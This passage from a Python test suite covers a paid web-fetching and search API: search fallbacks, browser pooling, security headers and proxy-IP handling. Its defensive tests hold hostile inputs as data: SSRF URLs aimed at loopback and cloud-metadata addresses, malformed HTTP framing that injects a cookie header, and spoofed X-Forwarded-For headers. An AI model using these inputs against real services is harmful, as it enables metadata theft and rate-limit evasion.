        raise UpstreamTimeoutError("upstream timeout")

    lite_fetcher = ProviderFetcher(api_handler=handler_fail, html=DDG_LITE_HTML)
    service2 = WebSearchService(lite_fetcher, backend="auto", brave_api_key=brave_key, tavily_api_key=tavily_key)
    hits2, backend2 = await service2.search_with_backend("l402", 5)
    assert backend2 == "duckduckgo_lite"
    assert [hit.url for hit in hits2] == ["https://lite.example/one", "https://lite.example/three"]
    assert len(lite_fetcher.api_calls) == 2
    assert lite_fetcher.calls[0]["url"].startswith("https://lite.duckduckgo.com/lite/?q=l402")

    # 3) Brave timeout -> DuckDuckGo Lite when no Tavily key is configured.
    def handler_timeout(method: str, url: str, headers: dict[str, str], payload: Any) -> Any:
        raise UpstreamTimeoutError("timeout")

    fetcher4 = ProviderFetcher(api_handler=handler_timeout, html=DDG_LITE_HTML)
    service4 = WebSearchService(fetcher4, backend="auto", brave_api_key=brave_key)
    _hits4, backend4 = await service4.search_with_backend("x", 5)
    assert backend4 == "duckduckgo_lite"
    assert len(fetcher4.api_calls) == 1

    # 4) No provider keys -> DuckDuckGo Lite challenge, then DuckDuckGo HTML.
    challenge = (
        "<html><body>Unfortunately, bots use DuckDuckGo too. "
        "Please complete the following challenge.</body></html>"
    )

    def fetch_challenge_then_html(url: str) -> FetchedPage:
        if "lite.duckduckgo.com" in url:
            return FetchedPage(url, url, 200, "text/html", challenge, len(challenge))
        return FetchedPage(url, url, 200, "text/html", DDG_HTML, len(DDG_HTML))

    fetcher3 = ProviderFetcher(fetch_handler=fetch_challenge_then_html)
    service3 = WebSearchService(fetcher3, backend="auto")
    hits3, backend3 = await service3.search_with_backend("l402", 5)
    assert backend3 == "duckduckgo_html"
    assert [hit.url for hit in hits3] == [
        "https://example.com/alpha?x=1",
        "https://example.org/beta",
        "https://example.net/gamma?a=1&b=2",
    ]
    assert fetcher3.api_calls == []
    assert len(fetcher3.calls) == 2

    # 5) Explicit DuckDuckGo backends keep their old behaviour and never call providers.
    explicit_fetcher = ProviderFetcher(api_handler=handler_fail, html=DDG_LITE_HTML)
    explicit = WebSearchService(
        explicit_fetcher, backend="duckduckgo_lite", brave_api_key=brave_key, tavily_api_key=tavily_key
    )
    _explicit_hits, explicit_backend = await explicit.search_with_backend("l402", 5)
    assert explicit_backend == "duckduckgo_lite"
    assert explicit_fetcher.api_calls == []


def test_search_bot_challenges_raise_clean_error_and_preserve_fair_billing(tmp_path: Path) -> None:
    lite_challenge = (
        "<html><body>Unfortunately, bots use DuckDuckGo too. "
        "Please complete the following challenge.</body></html>"
    )
    html_challenge = (
        "<html><body><form id='challenge-form'>Please verify you are human (captcha)</form></body></html>"
    )
    blocked = [True]

    def fetch_handler(url: str) -> FetchedPage:
        if blocked[0]:
            page = lite_challenge if "lite.duckduckgo.com" in url else html_challenge
            return FetchedPage(url, url, 200, "text/html", page, len(page))
        return FetchedPage(url, url, 200, "text/html", DDG_LITE_HTML, len(DDG_LITE_HTML))

    fetcher = ProviderFetcher(fetch_handler=fetch_handler)
    settings = make_free_settings(tmp_path, free_calls_per_window=2, search_backend="auto")
    app = make_app(settings, fetcher=fetcher, auditor=FakeAuditor())
    payload = {"query": "l402", "max_results": 3}
    with TestClient(app) as client:
        failed = client.post("/v1/web-search", json=payload)
        assert failed.status_code == 502
        assert failed.json()["error"] == "search_upstream_failed"
        assert db_rows(tmp_path, "SELECT COUNT(*) AS n FROM free_calls WHERE status = 'used'") == [{"n": 1}]
        blocked[0] = False
        ok = client.post("/v1/web-search", json=payload)
        assert ok.status_code == 200, ok.text
        assert ok.json()["backend"] == "duckduckgo_lite"
        assert ok.headers["x-free-calls-remaining"] == "0"
    # A valid result page that mentions "captcha" in its results is still accepted.
    hits, recognized = parse_lite_results(
        "<html><body><table><tr><td>"
        "<a class='result-link' href='https://captcha.example/'>Captcha Solver</a>"
        "</td></tr><tr><td class='result-snippet'>Solve captcha</td></tr>"
        "</table></body></html>",
        5,
    )
    assert recognized is True
    assert [hit.url for hit in hits] == ["https://captcha.example/"]


def test_search_provider_failures_do_not_leak_api_keys(tmp_path: Path, caplog: pytest.LogCaptureFixture) -> None:
    brave_key = "brave-super-secret-value"
    tavily_key = "tavily-super-secret-value"

    def handler(method: str, url: str, headers: dict[str, str], payload: Any) -> RawResponse:
        return _search_json(500 if "brave" in url else 503, {"error": f"bad key {brave_key} {tavily_key}"})

    fetcher = ProviderFetcher(api_handler=handler, html="<html><body>blocked</body></html>")
    settings = make_settings(
        tmp_path,
        search_backend="auto",
        brave_search_api_key=SecretStr(brave_key),
        tavily_api_key=SecretStr(tavily_key),
    )
    app = make_app(settings, fetcher=fetcher, auditor=FakeAuditor())
    payload = {"query": "secret test"}
    with caplog.at_level(logging.DEBUG):
        with TestClient(app) as client:
            challenge = request_challenge(client, "/v1/web-search", payload)
            response = client.post("/v1/web-search", json=payload, headers=auth_headers(challenge))
    assert response.status_code == 502
    assert response.json()["error"] == "search_upstream_failed"
    combined = response.text + str(dict(response.headers))
    assert brave_key not in combined and tavily_key not in combined
    assert brave_key not in caplog.text and tavily_key not in caplog.text
    # Fair billing: the unused single-use token is not consumed.
    assert app.state.store.is_consumed(macaroon_payment_id(challenge)) is False
    assert app.state.store.total_sats == 0


async def test_pooled_renderer_reuses_warm_browser_and_isolates_contexts(tmp_path: Path) -> None:
    table = {"public.test": ["93.184.216.34"]}
    seen_cookies: list[dict[str, str]] = []

    def on_goto(page: Any, harness: Any) -> None:
        seen_cookies.append(dict(page.context.cookies))
        page.context.cookies["session"] = f"secret-{len(seen_cookies)}"

    settings = make_settings(tmp_path, render_max_uses=25, render_max_concurrency=2)
    harness = FakePlaywrightHarness({"on_goto": on_goto})
    renderer = PlaywrightRenderer(settings, make_resolver({}, mutable=table), playwright_factory=harness.factory)
    try:
        first = await renderer.render("https://public.test/one")
        second = await renderer.render("https://public.test/two")
        assert first.url == "https://public.test/one" and second.url == "https://public.test/two"
        assert len(harness.launches) == 1  # one warm Chromium process
        assert len(harness.contexts) == 2
        assert harness.contexts[0] is not harness.contexts[1]
        assert seen_cookies == [{}, {}]  # nothing leaks from request 1 into request 2
        assert all(ctx.closed for ctx in harness.contexts)
        assert harness.browser_closes == 0
        assert harness.closed_browser is False
        # The context is still closed when navigation fails; the warm browser survives.
        harness.config["goto_error"] = RuntimeError("net::ERR_FAILED")
        with pytest.raises(RenderError):
            await renderer.render("https://public.test/boom")
        assert harness.contexts[-1].closed is True
        del harness.config["goto_error"]
        await renderer.render("https://public.test/three")
        assert len(harness.launches) == 1
        assert len(harness.contexts) == 4
    finally:
        await renderer.close()
    assert harness.exited is True and harness.closed_browser is True


async def test_pooled_renderer_recycles_after_max_uses_and_respawns_after_disconnect(tmp_path: Path) -> None:
    table = {"public.test": ["93.184.216.34"]}
    settings = make_settings(tmp_path, render_max_uses=2, render_max_concurrency=2)
    harness = FakePlaywrightHarness({"html": JS_RENDERED_HTML})
    renderer = PlaywrightRenderer(settings, make_resolver({}, mutable=table), playwright_factory=harness.factory)
    try:
        for _ in range(2):
            await renderer.render("https://public.test/app")
        assert len(harness.launches) == 1 and harness.context_closes == 2
        await renderer.render("https://public.test/app")  # third context -> recycle
        assert len(harness.launches) == 2
        assert harness.launches[0].closed is True
        assert harness.launches[1].closed is False
        assert harness.browser_closes == 1

        # Disconnect event: the next render respawns the Chromium process immediately.
        harness.launches[1].disconnect()
        await renderer.render("https://public.test/app")
        assert len(harness.launches) == 3
        assert harness.launches[1].closed is True
        assert harness.launches[2].closed is False

        # Silent crash (is_connected() is False without an event) is detected too.
        harness.launches[2].connected = False
        await renderer.render("https://public.test/app")
        assert len(harness.launches) == 4
        assert harness.launches[2].closed is True
        assert harness.launches[3].closed is False
        assert harness.browser_closes == 3
    finally:
        await renderer.close()
    assert harness.browser_closes == 4
    assert harness.exited is True
    # Every launch used the hardened flags (each context adds its own proxy).
    args = harness.launch_kwargs["args"]
    assert harness.launch_kwargs["chromium_sandbox"] is True
    assert "--js-flags=--max-old-space-size=256" in args
    assert "--disable-dev-shm-usage" in args
    assert "--proxy-bypass-list=<-loopback>" not in args
    assert all("--proxy-server" not in str(arg) for arg in args)
    assert "bypass" not in harness.context_kwargs["proxy"]
    assert harness.context_kwargs["permissions"] == []


async def test_pooled_renderer_enforces_concurrency_limit(tmp_path: Path) -> None:
    table = {"public.test": ["93.184.216.34"]}
    settings = make_settings(tmp_path, render_max_concurrency=1, render_max_uses=25)
    harness = FakePlaywrightHarness({"goto_delay": 0.03})
    renderer = PlaywrightRenderer(settings, make_resolver({}, mutable=table), playwright_factory=harness.factory)
    try:
        results = await asyncio.gather(*(renderer.render("https://public.test/app") for _ in range(3)))
        assert len(results) == 3
        assert harness.max_active_gotos == 1
        assert len(harness.launches) == 1
        assert len(harness.contexts) == 3
    finally:
        await renderer.close()

    settings2 = make_settings(tmp_path / "two", render_max_concurrency=2, render_max_uses=25)
    harness2 = FakePlaywrightHarness({"goto_delay": 0.05})
    renderer2 = PlaywrightRenderer(settings2, make_resolver({}, mutable=table), playwright_factory=harness2.factory)
    try:
        await asyncio.gather(*(renderer2.render("https://public.test/app") for _ in range(4)))
        assert harness2.max_active_gotos == 2
        assert len(harness2.launches) == 1
    finally:
        await renderer2.close()


def test_lifespan_shutdown_closes_pooled_browser_and_checkpoints_sqlite(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    table = {"public.test": ["93.184.216.34"]}
    settings = make_settings(tmp_path)
    harness = FakePlaywrightHarness({"html": JS_RENDERED_HTML})
    renderer = PlaywrightRenderer(settings, make_resolver({}, mutable=table), playwright_factory=harness.factory)
    checkpoint_calls: list[Any] = []
    original_checkpoint = StateStore.checkpoint

    def spy_checkpoint(self: StateStore) -> tuple[int, int, int] | None:
        result = original_checkpoint(self)
        checkpoint_calls.append(result)
        return result

    monkeypatch.setattr(StateStore, "checkpoint", spy_checkpoint)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor(), renderer=renderer)
    with TestClient(app) as client:
        rendered = client.portal.call(renderer.render, "https://public.test/app")
        assert rendered.status_code == 200
        assert len(harness.launches) == 1
        assert harness.closed_browser is False
    assert harness.exited is True and harness.closed_browser is True
    assert checkpoint_calls and checkpoint_calls[-1] is not None


def test_http_hardening_headers_l402_hints_and_no_store(tmp_path: Path) -> None:
    # This test exercises headers across all endpoints from one client IP; raise the
    # invoice-flooding cap so open challenges do not interfere with the header checks.
    settings = make_settings(
        tmp_path,
        max_open_invoices_per_ip=10,
        max_invoices_per_ip_per_hour=20,
        unpaid_max_open_invoices_per_network=100,
        unpaid_max_invoices_per_network_per_hour=100,
    )
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())

    def assert_security_headers(response: Any) -> None:
        assert response.headers["x-content-type-options"] == "nosniff"
        assert response.headers["x-frame-options"] == "DENY"
        assert response.headers["referrer-policy"] == "no-referrer"
        assert "camera=()" in response.headers["permissions-policy"]

    with TestClient(app) as client:
        for path in ("/", "/healthz", "/llms.txt", "/robots.txt", "/.well-known/agent.json", "/pricing", "/v1/models"):
            response = client.get(path)
            assert response.status_code == 200, path
            assert_security_headers(response)
        assert client.get("/v1/models").headers["cache-control"] == "no-store"
        for path, payload, price in (
            ("/v1/clean-markdown", {"url": "https://example.com/a"}, 10),
            ("/v1/extract-metadata", {"url": "https://example.com/a"}, 5),
            ("/v1/dns-ssl-audit", {"domain": "example.com"}, 15),
            ("/v1/web-search", {"query": "l402"}, 20),
            ("/v1/render-extract", {"url": "https://example.com/app"}, 35),
        ):
            response = client.post(path, json=payload)
            assert response.status_code == 402, path
            assert_security_headers(response)
            assert response.headers["cache-control"] == "no-store"
            assert response.headers["x-l402-price-sats"] == str(price), path
            assert response.headers["x-l402-topup-url"] == f"{PUBLIC_BASE}/v1/topup"
            assert response.headers["www-authenticate"].startswith('L402 macaroon="')
        topup = client.post("/v1/topup", json={"amount_sats": 500})
        assert topup.status_code == 402
        assert topup.headers["x-l402-price-sats"] == "500"
        assert topup.headers["x-l402-topup-url"] == f"{PUBLIC_BASE}/v1/topup"
        assert topup.headers["cache-control"] == "no-store"
        assert_security_headers(topup)
        payload = {"url": "https://example.com/a"}
        paid = client.post(
            "/v1/clean-markdown", json=payload, headers=auth_headers(request_challenge(client, "/v1/clean-markdown", payload))
        )
        assert paid.status_code == 200, paid.text
        assert paid.headers["cache-control"] == "no-store"
        assert_security_headers(paid)

    # Free-tier validation failure on /v1/* is also no-store with the security headers.
    free_app = make_app(make_free_settings(tmp_path / "free"), fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(free_app) as client:
        blocked = client.post("/v1/clean-markdown", json={"url": "http://127.0.0.1/secret"})
        assert blocked.status_code == 403
        assert blocked.headers["cache-control"] == "no-store"
        assert_security_headers(blocked)


def test_sqlite_quick_check_fails_fast_on_corruption_and_wal_checkpoint_runs(
    tmp_path: Path, caplog: pytest.LogCaptureFixture
) -> None:
    healthy = StateStore(tmp_path / "healthy.db", free_calls_per_window=5)
    healthy.initialize()
    result = healthy.checkpoint()
    assert result is not None and len(result) == 3
    healthy.close()
    # Closing an uninitialised store is a safe no-op and creates no database file.
    never = StateStore(tmp_path / "never.db", free_calls_per_window=5)
    never.close()
    assert not (tmp_path / "never.db").exists()

    bad_path = tmp_path / "corrupt" / "api_state.db"
    bad_path.parent.mkdir(parents=True)
    store = StateStore(bad_path, free_calls_per_window=5)
    store.initialize()
    connection = sqlite3.connect(str(bad_path))
    connection.execute("PRAGMA journal_mode = DELETE")
    connection.execute("INSERT INTO meta(key, value) VALUES('blob', ?)", ("x" * 300_000,))
    connection.commit()
    connection.close()
    data = bytearray(bad_path.read_bytes())
    assert len(data) > 16_384
    for offset in range(4096, len(data), 4096):
        data[offset : offset + 512] = b"\xff" * 512
    bad_path.write_bytes(bytes(data))

    bad_store = StateStore(bad_path, free_calls_per_window=5)
    caplog.clear()
    with caplog.at_level(logging.ERROR, logger="app.revenue"):
        with pytest.raises(StateStoreError):
            bad_store.initialize()
    assert "quick_check" in caplog.text.lower()
    # FastAPI startup fails fast on the corrupted database instead of serving traffic.
    settings = make_settings(tmp_path / "corrupt-app", state_db_path=bad_path)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with pytest.raises(StateStoreError):
        with TestClient(app):
            pass


async def test_ipv6_mapped_ipv4_and_redirect_chains_are_blocked() -> None:
    for url in (
        "http://[::ffff:127.0.0.1]/",
        "http://[::ffff:169.254.169.254]/latest/meta-data/",
        "http://[::ffff:10.0.0.1]/",
        "http://[::7f00:1]/",
        "http://[64:ff9b::7f00:1]/",
    ):
        with pytest.raises(SSRFBlockedError):
            parse_and_validate_url(url)
    resolver = make_resolver(
        {},
        mutable={
            "mapped.test": ["::ffff:127.0.0.1"],
            "meta.test": ["::ffff:169.254.169.254"],
            "public.test": ["93.184.216.34"],
        },
    )
    for host in ("mapped.test", "meta.test"):
        with pytest.raises(SSRFBlockedError):
            await resolver.resolve_public_ips(host, 80)
    guard = BrowserRequestGuard(resolver)
    for url in ("http://[::ffff:127.0.0.1]/", "http://mapped.test/", "https://meta.test/"):
        allowed, reason = await guard.check_http_url(url)
        assert allowed is False and reason != "ok", (url, reason)

    proxy = SafeBrowserProxy(resolver, connect_timeout=1.0)
    port = await proxy.start()
    opened: list[tuple[str, int]] = []

    async def fake_upstream(ip: str, upstream_port: int) -> Any:
        opened.append((ip, upstream_port))
        raise AssertionError("must not connect")

    proxy._open_upstream = fake_upstream  # type: ignore[method-assign]
    try:
        for payload in (
            b"CONNECT [::ffff:127.0.0.1]:443 HTTP/1.1\r\nHost: [::ffff:127.0.0.1]:443\r\n\r\n",
            b"GET http://[::ffff:127.0.0.1]/secret HTTP/1.1\r\nHost: x\r\n\r\n",
            b"GET http://mapped.test/ HTTP/1.1\r\nHost: mapped.test\r\n\r\n",
        ):
            reader, writer = await asyncio.open_connection("127.0.0.1", port)
            try:
                writer.write(payload)
                await writer.drain()
                data = await asyncio.wait_for(reader.read(), timeout=2.0)
            finally:
                writer.close()
            assert b" 403 " in data[:20], (payload, data[:80])
        assert opened == []
    finally:
        await proxy.close()

    # Redirect chain: a public URL redirecting to an IPv4-mapped loopback address is blocked.
    fetcher = SafeFetcher(resolver=resolver, timeout_seconds=1.0, connect_timeout_seconds=1.0)
    responses = [RawResponse(status=302, headers={"location": "http://[::ffff:127.0.0.1]/admin"}, body=b"")]

    async def fake_fetch_once(target: Any) -> RawResponse:
        return responses.pop(0)

    fetcher._fetch_once = fake_fetch_once  # type: ignore[method-assign]
    try:
        with pytest.raises(SSRFBlockedError):
            await fetcher.fetch("https://public.test/start")
    finally:
        await fetcher.close()


async def test_plain_http_proxy_rejects_malformed_upstream_response_framing() -> None:
    table = {"public.test": ["93.184.216.34"]}
    resolver = make_resolver({}, mutable=table)
    cases = (
        b"HTTP/1.1 200 OK\r\nContent-Length: 5\r\nContent-Length: 99\r\n\r\nhello",
        b"HTTP/1.1 200 OK\r\nContent-Length: 5\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n",
        b"HTTP/1.1 200 OK\r\nContent-Length: 5, 6\r\n\r\nhello",
        b"HTTP/1.1 200 OK\r\nTransfer-Encoding: gzip\r\n\r\nhello",
        b"HTTP/1.1 200 OK\r\nX-Test: ok\nSet-Cookie: evil=1\r\nContent-Length: 5\r\n\r\nhello",
        b"HTTP/1.1 200 OK\nSet-Cookie: evil=1\r\nContent-Length: 5\r\n\r\nhello",
    )

    class RecordingWriter:
        def __init__(self) -> None:
            self.closed = False

        def write(self, chunk: bytes) -> None:
            return None

        async def drain(self) -> None:
            return None

        def close(self) -> None:
            self.closed = True

    for raw in cases:
        proxy = SafeBrowserProxy(resolver, connect_timeout=1.0)
        port = await proxy.start()
        upstream_writer = RecordingWriter()

        async def fake_upstream(ip: str, upstream_port: int, raw: bytes = raw) -> tuple[asyncio.StreamReader, Any]:
            reader = asyncio.StreamReader()
            reader.feed_data(raw)
            return reader, upstream_writer

        proxy._open_upstream = fake_upstream  # type: ignore[method-assign]
        try:
            reader, writer = await asyncio.open_connection("127.0.0.1", port)
            try:
                writer.write(b"GET http://public.test/ HTTP/1.1\r\nHost: public.test\r\n\r\n")
                await writer.drain()
                data = await asyncio.wait_for(reader.read(), timeout=2.0)
            finally:
                writer.close()
            assert data.startswith(b"HTTP/1.1 502 Bad Gateway\r\n"), (raw, data[:120])
            assert b"Content-Length: 99" not in data and b"hello" not in data
            assert b"evil=1" not in data
            assert upstream_writer.closed is True
        finally:
            await proxy.close()


async def test_plain_http_proxy_normalizes_identical_duplicate_content_length() -> None:
    table = {"public.test": ["93.184.216.34"]}
    proxy = SafeBrowserProxy(make_resolver({}, mutable=table), connect_timeout=1.0)
    port = await proxy.start()
    upstream_writer = type("W", (), {"closed": False, "write": lambda self, c: None, "drain": lambda self: asyncio.sleep(0), "close": lambda self: setattr(self, "closed", True)})()
    raw = b"HTTP/1.1 200 OK\r\nContent-Length: 5\r\nContent-Length: 5\r\n\r\nhello"

    async def fake_upstream(ip: str, upstream_port: int) -> tuple[asyncio.StreamReader, Any]:
        reader = asyncio.StreamReader()
        reader.feed_data(raw)
        return reader, upstream_writer

    proxy._open_upstream = fake_upstream  # type: ignore[method-assign]
    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        try:
            writer.write(b"GET http://public.test/ HTTP/1.1\r\nHost: public.test\r\n\r\n")
            await writer.drain()
            data = await asyncio.wait_for(reader.read(), timeout=2.0)
        finally:
            writer.close()
        assert data == b"HTTP/1.1 200 OK\r\nContent-Length: 5\r\nConnection: close\r\n\r\nhello"
    finally:
        await proxy.close()


async def test_renderer_queue_wait_counts_toward_the_hard_deadline(tmp_path: Path) -> None:
    table = {"public.test": ["93.184.216.34"]}
    settings = make_settings(tmp_path, render_max_concurrency=1).model_copy(
        update={"render_timeout_seconds": 0.4}
    )
    harness = FakePlaywrightHarness({"goto_delay": 0.25})
    renderer = PlaywrightRenderer(settings, make_resolver({}, mutable=table), playwright_factory=harness.factory)
    try:
        started = time.monotonic()
        results = await asyncio.gather(
            renderer.render("https://public.test/one"),
            renderer.render("https://public.test/two"),
            return_exceptions=True,
        )
        elapsed = time.monotonic() - started
        assert sum(isinstance(result, RenderedPage) for result in results) == 1
        assert sum(isinstance(result, UpstreamTimeoutError) for result in results) == 1
        # The queued render gets only the remaining deadline budget after it acquires the
        # slot (0.4 s timeout, 0.25 s first render), so it fails at ~0.4 s instead of
        # finishing a full second render.
        assert elapsed < 0.65
        assert harness.max_active_gotos == 1
        assert len(harness.goto_calls) == 2
        assert len(harness.contexts) == 2
        assert all(ctx.closed for ctx in harness.contexts)
    finally:
        await renderer.close()


def test_trusted_proxy_header_config_and_hop_peer_rules(tmp_path: Path) -> None:
    defaults = make_settings(tmp_path)
    assert defaults.trusted_proxy_header == "X-Forwarded-For"
    assert defaults.trusted_proxy_hops == 1
    for header in ("X-Forwarded-For", "CF-Connecting-IP", "X-Real-IP"):
        assert make_settings(tmp_path, trusted_proxy_header=header).trusted_proxy_header == header
    for bad_header in ("x-forwarded-for", "Forwarded", "Bingbot", ""):
        with pytest.raises(ValidationError):
            make_settings(tmp_path, trusted_proxy_header=bad_header)
    with pytest.raises(ValidationError):
        make_settings(tmp_path, trusted_proxy_hops=0)
    with pytest.raises(ValidationError):
        make_settings(tmp_path, trusted_proxy_hops=21)
    assert make_settings(tmp_path, trusted_proxy_hops=5).trusted_proxy_hops == 5

    def scope(headers: list[tuple[bytes, bytes]], client: tuple[str, int]) -> dict[str, Any]:
        return {"type": "http", "headers": headers, "client": client}

    multi = scope([(b"x-forwarded-for", b"203.0.113.5, 198.51.100.7, 172.18.0.1")], ("127.0.0.1", 443))
    assert get_client_ip(multi, True) == "172.18.0.1"
    assert get_client_ip(multi, True, trusted_proxy_hops=2) == "198.51.100.7"
    assert get_client_ip(multi, True, trusted_proxy_hops=3) == "203.0.113.5"
    # Fewer hops than requested or an invalid selected hop falls back to the socket peer.
    assert get_client_ip(multi, True, trusted_proxy_hops=4) == "127.0.0.1"
    invalid = scope([(b"x-forwarded-for", b"203.0.113.5, not-an-ip")], ("127.0.0.1", 443))
    assert get_client_ip(invalid, True) == "127.0.0.1"
    # A non-loopback/non-private peer cannot use proxy headers to spoof its identity.
    public_peer = scope(
        [
            (b"x-forwarded-for", b"203.0.113.5"),
            (b"cf-connecting-ip", b"203.0.113.6"),
            (b"x-real-ip", b"203.0.113.7"),
        ],
        ("198.51.100.4", 443),
    )
    assert get_client_ip(public_peer, True) == "198.51.100.4"
    assert get_client_ip(public_peer, True, trusted_proxy_header="CF-Connecting-IP") == "198.51.100.4"
    assert get_client_ip(public_peer, True, trusted_proxy_header="X-Real-IP") == "198.51.100.4"
    private_peer = scope([(b"x-real-ip", b"203.0.113.7")], ("172.18.0.1", 443))
    assert get_client_ip(private_peer, True, trusted_proxy_header="X-Real-IP") == "172.18.0.1"
    assert get_client_ip(
        private_peer, True, trusted_proxy_header="X-Real-IP", trusted_proxy_ips="172.18.0.0/16"
    ) == "203.0.113.7"
    spoof_scope = scope([(b"x-forwarded-for", b"203.0.113.99")], ("172.20.0.5", 443))
    assert get_client_ip(spoof_scope, True) == "172.20.0.5"
    loopback_peer = scope([(b"x-real-ip", b"203.0.113.7")], ("127.0.0.1", 443))
    assert get_client_ip(loopback_peer, True, trusted_proxy_header="X-Real-IP") == "203.0.113.7"
    # Only the configured header is read: CF-Connecting-IP mode ignores X-Forwarded-For.
    cf_only = scope(
        [(b"cf-connecting-ip", b"203.0.113.8"), (b"x-forwarded-for", b"203.0.113.9")],
        ("127.0.0.1", 443),
    )
    assert get_client_ip(cf_only, True, trusted_proxy_header="CF-Connecting-IP") == "203.0.113.8"
    assert get_client_ip(cf_only, True) == "203.0.113.9"
    # Duplicate header lines are combined in wire order; the rightmost entry wins.
    dup_xff = scope(
        [(b"x-forwarded-for", b"203.0.113.66"), (b"x-forwarded-for", b"203.0.113.10")],
        ("127.0.0.1", 443),
    )
    assert get_client_ip(dup_xff, True) == "203.0.113.10"
    assert get_client_ip(dup_xff, True, trusted_proxy_hops=2) == "203.0.113.66"
    dup_cf = scope(
        [(b"cf-connecting-ip", b"203.0.113.66"), (b"cf-connecting-ip", b"203.0.113.10")],
        ("127.0.0.1", 443),
    )
    assert get_client_ip(dup_cf, True, trusted_proxy_header="CF-Connecting-IP") == "203.0.113.10"
    dup_real = scope(
        [(b"x-real-ip", b"203.0.113.66"), (b"x-real-ip", b"203.0.113.10")],
        ("127.0.0.1", 443),
    )
    assert get_client_ip(dup_real, True, trusted_proxy_header="X-Real-IP") == "203.0.113.10"


def test_trusted_proxy_spoofing_rejected_under_funnel_configuration(tmp_path: Path) -> None:
    settings = make_settings(
        tmp_path,
        rate_limit_requests=2,
        rate_limit_window_seconds=60,
        trust_proxy_headers=True,
    )
    assert settings.trusted_proxy_header == "X-Forwarded-For"
    assert settings.trusted_proxy_hops == 1
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app, client=("127.0.0.1", 50000)) as client:
        real = {"X-Forwarded-For": "203.0.113.10"}
        assert client.get("/v1/topup", headers=real).status_code == 200
        assert client.get("/v1/topup", headers=real).status_code == 200
        # The rightmost hop is exhausted. Spoofed CF-Connecting-IP / X-Real-IP and a spoofed
        # leftmost X-Forwarded-For entry must not select a fresh bucket.
        spoofed_cf = client.get(
            "/v1/topup",
            headers={"X-Forwarded-For": "203.0.113.10", "CF-Connecting-IP": "198.51.100.55"},
        )
        assert spoofed_cf.status_code == 429
        spoofed_left = client.get(
            "/v1/topup",
            headers={
                "X-Forwarded-For": "198.51.100.55, 203.0.113.10",
                "CF-Connecting-IP": "192.0.2.9",
                "X-Real-IP": "192.0.2.8",
            },
        )
        assert spoofed_left.status_code == 429
        spoofed_duplicate = client.get(
            "/v1/topup",
            headers=[("X-Forwarded-For", "198.51.100.55"), ("X-Forwarded-For", "203.0.113.10")],
        )
        assert spoofed_duplicate.status_code == 429
        # With no X-Forwarded-For, CF-Connecting-IP and X-Real-IP are ignored and the peer
        # bucket is used; changing spoofed headers cannot create new buckets.
        for index in range(2):
            peer_ok = client.get(
                "/v1/topup",
                headers={"CF-Connecting-IP": f"198.51.100.{index}", "X-Real-IP": f"192.0.2.{index}"},
            )
            assert peer_ok.status_code == 200, index
        peer_limited = client.get(
            "/v1/topup",
            headers={"CF-Connecting-IP": "198.51.100.99", "X-Real-IP": "192.0.2.99"},
        )
        assert peer_limited.status_code == 429

    # A direct public peer cannot spoof proxy headers even when TRUST_PROXY_HEADERS=true.
    direct_settings = make_settings(
        tmp_path / "direct",
        rate_limit_requests=1,
        rate_limit_window_seconds=60,
        trust_proxy_headers=True,
    )
    direct_app = make_app(direct_settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(direct_app, client=("198.51.100.4", 50000)) as client:
        first = client.get("/v1/topup", headers={"X-Forwarded-For": "203.0.113.5"})
        second = client.get("/v1/topup", headers={"X-Forwarded-For": "203.0.113.6"})
        assert first.status_code == 200 and second.status_code == 429


def test_topup_get_and_favicon_are_free_discovery_endpoints(tmp_path: Path) -> None:
    settings = make_free_settings(tmp_path)
    converter = SatsEurConverter(80_000.0, tickers=())
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor(), eur_converter=converter)
    with TestClient(app) as client:
        topup = client.get("/v1/topup")
        favicon = client.get("/favicon.ico")
        llms = client.get("/llms.txt").text
        schema = client.get("/openapi.json").json()
        posted = client.post("/v1/topup", json={"amount_sats": 100})
        assert db_rows(tmp_path, "SELECT * FROM free_calls") == []

    assert topup.status_code == 200
    assert topup.headers["content-type"].startswith("application/json")
    assert topup.headers["cache-control"] == "no-store"
    assert topup.headers["x-content-type-options"] == "nosniff"
    assert "www-authenticate" not in topup.headers
    data = topup.json()
    assert data["currency"] == "sat"
    assert data["btc_eur_rate"] == 80_000.0 and data["btc_eur_rate_source"] == "fallback"
    assert data["endpoint"] == f"{PUBLIC_BASE}/v1/topup" and data["method"] == "POST"
    assert data["amounts_sats"] == [5000, 500, 100]
    assert [tier["amount_sats"] for tier in data["tiers"]] == [5000, 500, 100]
    for tier in data["tiers"]:
        assert tier["estimated_eur"] == pytest.approx(tier["amount_sats"] * 80_000.0 / 100_000_000.0)
    assert data["macaroon_validity_seconds"] == settings.prepaid_macaroon_expiry_seconds
    assert data["macaroon_validity_days"] == 365.0
    assert data["invoice_expiry_seconds"] == settings.invoice_expiry_seconds
    assert data["balance_header"] == "X-L402-Balance-Remaining"
    assert data["multi_use"] is True
    assert data["how_to_initiate"] and f"POST {PUBLIC_BASE}/v1/topup" in data["how_to_initiate"][0]
    assert f"{PUBLIC_BASE}/v1/topup" in llms
    assert "get" in schema["paths"]["/v1/topup"] and "post" in schema["paths"]["/v1/topup"]
    assert posted.status_code == 402 and posted.json()["price_sats"] == 100

    assert favicon.status_code == 200
    assert favicon.headers["content-type"].startswith("image/svg+xml")
    assert favicon.headers["cache-control"] == "public, max-age=86400"
    assert favicon.headers["x-content-type-options"] == "nosniff"
    assert "www-authenticate" not in favicon.headers
    assert "<svg" in favicon.text and "<path" in favicon.text and "#f7931a" in favicon.text


def test_changelog_readme_badge_and_docs_use_permanent_url() -> None:
    root = PROJECT_ROOT
    changelog = (root / "CHANGELOG.md").read_text(encoding="utf-8")
    lowered = changelog.lower()
    for heading in ("## [1.1.2]", "## [1.1.1]", "## [1.1.0]", "## [1.0.0]"):
        assert heading in changelog, heading
    for needle in (
        "tailscale funnel",
        "agent card",
        "pricing",
        "models",
        "robots.txt",
        "pooled",
        "isolated",
        "brave",
        "tavily",
        "duckduckgo",
        "timeout",
        "ipv6",
        "framing",
        "trusted-proxy",
        "prepaid",
        "fair billing",
        "wal",
